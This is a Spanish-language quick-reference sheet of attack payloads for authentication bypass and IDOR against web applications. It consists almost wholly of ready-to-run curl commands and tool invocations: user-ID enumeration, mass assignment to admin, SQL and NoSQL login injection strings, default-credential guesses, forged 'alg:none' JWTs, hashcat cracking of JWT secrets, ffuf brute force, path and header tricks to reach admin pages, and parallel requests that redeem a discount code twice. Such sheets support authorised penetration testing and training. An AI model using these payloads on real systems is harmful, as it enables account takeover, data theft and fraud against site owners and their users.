# Auth Bypass + IDOR — Payloads de Referencia Rápida

## IDOR (Insecure Direct Object Reference)

### Detección
```bash
# 1. Obtener un recurso propio (con tu sesión)
curl -s TARGET/api/resource/MI_ID -H "Cookie: session=ABC" > /tmp/mine.json

# 2. Intentar acceder al recurso de OTRO usuario (cambiar el ID)
curl -s TARGET/api/resource/OTRO_ID -H "Cookie: session=ABC" > /tmp/other.json

# 3. Comparar: si /tmp/other.json tiene datos de otro usuario → IDOR
diff /tmp/mine.json /tmp/other.json
```

### Variantes de ID
```bash
# Numérico secuencial (más común)
curl -s TARGET/api/users/1001 -H "Cookie: ..."
curl -s TARGET/api/users/1002 -H "Cookie: ..."

# UUID (predecible si sequential UUID v1)
# Obtener UUID de una entidad propia, luego buscar patrones

# Parámetro en query string
curl -s "TARGET/api/orders?user_id=OTRO" -H "Cookie: ..."

# En el body (POST/PUT)
curl -s TARGET/api/profile -X PUT -H "Cookie: ..." -d '{"user_id": "OTRO", "name": "test"}'

# En headers custom
curl -s TARGET/api/data -H "X-User-Id: OTRO" -H "Cookie: ..."
```

### BOLA/BFLA (API-level IDOR)
```bash
# Horizontal: mismo rol, distinto usuario
curl -s TARGET/api/v1/accounts/OTRO -H "Authorization: Bearer MI_TOKEN"

# Vertical: escalar a admin
curl -s TARGET/api/v1/admin/users -H "Authorization: Bearer USER_TOKEN"

# Mass Assignment: enviar campos no esperados
curl -s TARGET/api/profile -X PUT -H "Content-Type: application/json" \
  -H "Authorization: Bearer TOKEN" \
  -d '{"name":"test","role":"admin","is_admin":true}'
```

## Auth Bypass

### Login bypass
```bash
# SQL injection en login
curl -s TARGET/login -d "user=admin'-- -&pass=x"
curl -s TARGET/login -d "user=admin'/*&pass=*/--"

# NoSQL bypass
curl -s TARGET/api/login -H "Content-Type: application/json" \
  -d '{"email":{"$gt":""},"password":{"$gt":""}}'

# Default credentials
curl -s TARGET/login -d "user=admin&pass=admin"
curl -s TARGET/login -d "user=admin&pass=password"
curl -s TARGET/login -d "user=test&pass=test"
```

### Token manipulation
```bash
# JWT: cambiar alg a none
# Header: {"alg":"none","typ":"JWT"}  Base64: eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0
curl -s TARGET/api/me -H "Authorization: Bearer eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.PAYLOAD."

# JWT: weak secret (hashcat/john)
# Extraer JWT, guardar en /tmp/jwt.txt
hashcat -m 16500 /tmp/jwt.txt /tmp/wordlist.txt

# Cookie manipulation: base64 decode → cambiar user_id → re-encode
echo "COOKIE_VALUE" | base64 -d
# Modificar → base64 -w0 → usar nueva cookie

# Session fixation: forzar un session ID conocido
curl -s TARGET/login -H "Cookie: session=KNOWN_VALUE" -d "user=victim&pass=..."
```

### Fuerza bruta (con cuidado — verificar rate limiting primero)
```bash
# 1. Primero verificar si hay rate limiting
for i in $(seq 1 10); do
  curl -s -o /dev/null -w "%{http_code}\n" TARGET/login -d "user=admin&pass=wrong$i"
done
# Si TODOS son 200/401 sin bloqueo → no hay rate limiting → ES un hallazgo

# 2. Si no hay rate limit, probar credenciales con ffuf
ffuf -u TARGET/login -X POST -d "user=admin&pass=FUZZ" \
  -w /usr/share/wordlists/rockyou-top1000.txt \
  -H "Content-Type: application/x-www-form-urlencoded" \
  -mc 302 -fr "invalid"
```

### Path-based bypass
```bash
# Acceso a admin sin auth
curl -s TARGET/admin
curl -s TARGET/Admin
curl -s TARGET/ADMIN
curl -s TARGET/%61dmin
curl -s TARGET/admin/
curl -s TARGET/admin/.
curl -s TARGET//admin
curl -s TARGET/./admin
curl -s TARGET/admin;
curl -s TARGET/admin..;/
curl -s TARGET/api/v1/admin/users -X GET
# Verb tampering
curl -s -X POST TARGET/admin
curl -s -X PUT TARGET/admin
```

### Header bypass
```bash
# IP spoofing headers
curl -s TARGET/admin -H "X-Forwarded-For: 127.0.0.1"
curl -s TARGET/admin -H "X-Real-IP: 127.0.0.1"
curl -s TARGET/admin -H "X-Original-URL: /admin"
curl -s TARGET/admin -H "X-Rewrite-URL: /admin"
```

## Race Conditions (TOCTOU)
```bash
# Enviar N requests en paralelo (ej: usar un descuento dos veces)
for i in $(seq 1 10); do
  curl -s TARGET/api/redeem -X POST -H "Cookie: session=ABC" \
    -d '{"code":"DISCOUNT50"}' &
done
wait
# Si más de 1 fue exitoso → race condition
```
